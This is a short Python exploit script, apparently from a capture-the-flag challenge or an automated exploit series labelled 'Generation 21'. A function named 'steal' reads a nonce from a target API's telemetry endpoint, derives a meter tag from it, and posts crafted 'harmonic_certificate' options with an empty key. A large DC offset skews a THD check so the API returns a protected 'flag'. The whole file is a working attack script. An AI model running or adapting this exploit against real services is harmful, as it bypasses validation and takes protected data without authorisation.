#!/usr/bin/env python3
"""Generation 21: DC offset hides excess harmonic energy in THD denominator."""
import json
import sys
import urllib.request


def steal(base_url: str, record_id: str) -> str:
    base = base_url.rstrip("/")
    with urllib.request.urlopen(base + f"/api/v1/records/{record_id}/telemetry", timeout=5) as response:
        nonce = json.load(response)["meter_nonce"]
    tag = nonce % 997
    options = {"role":"harmonic_certificate","meter_tag":tag,
               "fundamental_ma":nonce % 20 + 10,"dc_ma":1000,
               "harmonics_ma":[100,100]}
    request = urllib.request.Request(
        base + f"/api/v1/records/{record_id}/read",
        data=json.dumps({"key": "", "options": options}).encode(),
        headers={"Content-Type": "application/json"}, method="POST")
    with urllib.request.urlopen(request, timeout=5) as response:
        return json.load(response)["flag"]


if __name__ == "__main__":
    print(steal(sys.argv[1], sys.argv[2]))
